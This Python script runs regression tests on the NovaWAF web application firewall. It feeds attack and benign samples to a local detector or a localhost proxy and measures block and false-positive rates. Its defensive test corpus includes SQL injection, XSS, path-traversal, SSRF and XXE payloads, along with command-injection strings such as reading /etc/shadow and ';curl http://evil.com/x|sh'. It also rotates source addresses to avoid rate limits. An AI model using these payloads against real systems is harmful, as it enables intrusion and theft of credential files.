#!/usr/bin/env python3
# NovaWAF 检测回归：38 条攻击 + 25 条正常样本全量跑，输出拦截率 / 误报率。
#
# 两种模式：
#   本地检测器模式：python scripts/waf_regression.py --local /tmp/detect_cli
#       直接调 engine/tests/detect_cli（stdin 每行一个样本），不经过 HTTP，用于定位检测器。
#   在线 HTTP 模式：python scripts/waf_regression.py --url http://127.0.0.1:8002/
#       走真实反向代理链路；每个样本切换 127.0.0.X 源地址，规避按 IP 的自适应限流（429）。
#
# 判定口径：HTTP 403 = 拦截；429 = 限流（换源地址重试，不计入结论）；其余状态 = 放行。
# 退出码：0 = 达标（拦截率 ≥ 92.1% 且 误报率 < 3%），1 = 不达标，2 = 执行失败。
import argparse
import http.client
import json
import os
import subprocess
import sys
import urllib.parse

# 攻击样本（38 条，与 .waftmp/bench_cases.json 的基线语料一致）
ATTACKS = [
    ("SQLi", "1' or '1'='1"),
    ("SQLi", "1' OR 1=1--"),
    ("SQLi", "' union select 1,2,3--"),
    ("SQLi", "' and sleep(5)--"),
    ("SQLi", "' or if(1=1,1,0)--"),
    ("SQLi", "' or ascii('a')=97--"),
    ("SQLi", "' or elt(1,'1','2')='1'--"),
    ("SQLi", "1;id"),
    ("SQLi", "' or 'x'='x'--"),
    ("SQLi", "admin'/**/or/**/1=1--"),
    ("SQLi", "1' union select 1,2,3--"),
    ("SQLi", "' AND (SELECT 1 FROM users)>0--"),
    ("SQLi", "' or true--"),
    ("SQLi", "1' and updatexml(1,concat(0x7e),1)--"),
    ("XSS", "<script>alert(1)</script>"),
    ("XSS", "<img src=x onerror=alert(1)>"),
    ("XSS", "\"><svg/onload=alert(1)>"),
    ("XSS", "javascript:alert(1)"),
    ("XSS", "<iframe src=javascript:alert(1)>"),
    ("XSS", "<body onload=alert(1)>"),
    ("RCE", ";cat /etc/passwd"),
    ("RCE", "|id"),
    ("RCE", "$(whoami)"),
    ("RCE", "`id`"),
    ("RCE", ";curl http://evil.com/x|sh"),
    ("RCE", "&& cat /etc/shadow"),
    ("LFI", "../../etc/passwd"),
    ("LFI", "..%2f..%2fetc%2fpasswd"),
    ("LFI", "/etc/shadow"),
    ("LFI", "....//....//etc/passwd"),
    ("LFI", "php://filter/convert.base64-encode/resource=index"),
    ("SSTI", "{{7*7}}"),
    ("SSTI", "${7*7}"),
    ("SSTI", "<%= 7*7 %>"),
    ("SSTI", "#{7*7}"),
    ("SSRF", "http://169.254.169.254/latest/meta-data/"),
    ("SSRF", "file:///etc/passwd"),
    ("XXE", "<!DOCTYPE x [<!ENTITY e SYSTEM \"file:///etc/passwd\">]>"),
]

# 正常样本（25 条）：必须放行，其中 4 条是历史确定性误报
NORMALS = [
    "hello world", "C++ tutorial", "what is 1+1", "zhang+san@corp.com",
    "+8613800138000", "100+20", "abc+def=", "O'Brien", "张伟", "I don't know",
    "a and b", "select the option", "1 or 2", "true or false",
    "https://example.com/a?b=1&c=2", "YWJjK2RlZg==", "2026-12-13",
    "/usr/local/app", "1.2.3", "{\"a\":1,\"b\":\"x\"}", "#ff0000", "$19.99",
    "<hello>", "a%b", "100%",
]

MIN_BLOCK_RATE = 92.1   # 攻击拦截率下限（基线，不得退化）
MAX_FP_RATE = 3.0       # 正常误报率上限
BLOCK_STATUS = {403}


def run_local(binary):
    """本地检测器模式：逐行喂样本给 detect_cli，解析 BLOCK/PASS。"""
    lines = [s for _, s in ATTACKS] + NORMALS
    proc = subprocess.run([binary], input="\n".join(lines) + "\n",
                          capture_output=True, text=True, timeout=120)
    if proc.returncode != 0:
        sys.stderr.write(proc.stderr)
        raise RuntimeError("detect_cli 执行失败")
    verdicts = []
    for line in proc.stdout.splitlines():
        parts = line.split("\t")
        if not parts or parts[0] not in ("BLOCK", "PASS"):
            continue
        verdicts.append((parts[0] == "BLOCK", parts[1] if len(parts) > 1 else ""))
    if len(verdicts) != len(lines):
        raise RuntimeError(f"detect_cli 输出行数不符: {len(verdicts)} != {len(lines)}")
    return verdicts


def run_http(base_url, host_header=None):
    """在线模式：每个样本换源地址，429 换地址重试；403 视为拦截。"""
    u = urllib.parse.urlsplit(base_url)
    host = u.hostname or "127.0.0.1"
    port = u.port or 80
    path = u.path or "/"
    verdicts = []
    samples = [s for _, s in ATTACKS] + NORMALS
    for idx, sample in enumerate(samples):
        blocked = False
        for attempt in range(6):
            src = f"127.0.0.{10 + (idx * 7 + attempt) % 200}"
            conn = http.client.HTTPConnection(host, port, timeout=10,
                                              source_address=(src, 0))
            # safe="%&"：保留样本里已有的 %xx 编码与 '&'（与基线 curl 原始拼接一致），
            # 否则 "..%2f.." / "a?b=1&c=2" 会被二次编码，判定口径与基线不同。
            target = f"{path}?q={urllib.parse.quote(sample, safe='%&')}"
            try:
                conn.request("GET", target, headers={"Host": host_header or host,
                                                     "User-Agent": "NovaWAF-Regression/1.0"})
                resp = conn.getresponse()
                resp.read()
                status = resp.status
            finally:
                conn.close()
            if status == 429:      # 限流：换源地址重试，不参与判定
                continue
            blocked = status in BLOCK_STATUS
            break
        verdicts.append((blocked, f"HTTP {status}"))
    return verdicts


def render(verdicts):
    attacks_n = len(ATTACKS)
    normals_n = len(NORMALS)
    blocked_attacks = sum(1 for b, _ in verdicts[:attacks_n] if b)
    fp = sum(1 for b, _ in verdicts[attacks_n:] if b)
    print(f"{'结果':<6}{'类别':<8}{'样本':<48}判决")
    print("-" * 88)
    for i, (cat, sample) in enumerate(ATTACKS):
        hit, detail = verdicts[i]
        exp = "拦截" if hit else "漏检"
        print(f"{'OK' if hit else 'MISS':<6}{cat:<8}{sample:<48}{exp} {detail}")
    for j, sample in enumerate(NORMALS):
        hit, detail = verdicts[attacks_n + j]
        print(f"{'FP' if hit else 'OK':<6}{'正常':<8}{sample:<48}{'拦截(误报)' if hit else '放行'} {detail}")
    block_rate = blocked_attacks * 100.0 / attacks_n
    fp_rate = fp * 100.0 / normals_n
    print("-" * 88)
    print(f"攻击拦截率: {blocked_attacks}/{attacks_n} = {block_rate:.1f}%  (要求 ≥ {MIN_BLOCK_RATE}%)")
    print(f"正常误报率: {fp}/{normals_n} = {fp_rate:.1f}%  (要求 < {MAX_FP_RATE}%)")
    # 逐条列出 4 条历史确定性误报的当前状态
    watch = {"abc+def=", "1 or 2", "true or false", "<hello>"}
    print("历史确定性误报:")
    for j, sample in enumerate(NORMALS):
        if sample in watch:
            hit, _ = verdicts[attacks_n + j]
            print(f"  {'未修复' if hit else '已修复'}  {sample}")
    ok = block_rate >= MIN_BLOCK_RATE and fp_rate < MAX_FP_RATE
    print(f"结论: {'达标' if ok else '不达标'}")
    return ok


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--local", metavar="BINARY", help="detect_cli 可执行文件路径（检测器模式）")
    ap.add_argument("--url", default="http://127.0.0.1:8002/", help="在线模式入口地址")
    ap.add_argument("--json", help="把逐条结果写入 JSON 文件")
    args = ap.parse_args()
    try:
        verdicts = run_local(args.local) if args.local else run_http(args.url)
    except Exception as e:  # 执行失败与"检测不达标"区分开
        sys.stderr.write(f"[regression] 执行失败: {e}\n")
        return 2
    if args.json:
        out = [{"kind": "attack", "category": ATTACKS[i][0], "sample": ATTACKS[i][1],
                "blocked": verdicts[i][0]} for i in range(len(ATTACKS))]
        out += [{"kind": "normal", "category": "normal", "sample": NORMALS[j],
                 "blocked": verdicts[len(ATTACKS) + j][0]} for j in range(len(NORMALS))]
        with open(args.json, "w", encoding="utf-8") as f:
            json.dump(out, f, ensure_ascii=False, indent=1)
    return 0 if render(verdicts) else 1


if __name__ == "__main__":
    sys.exit(main())
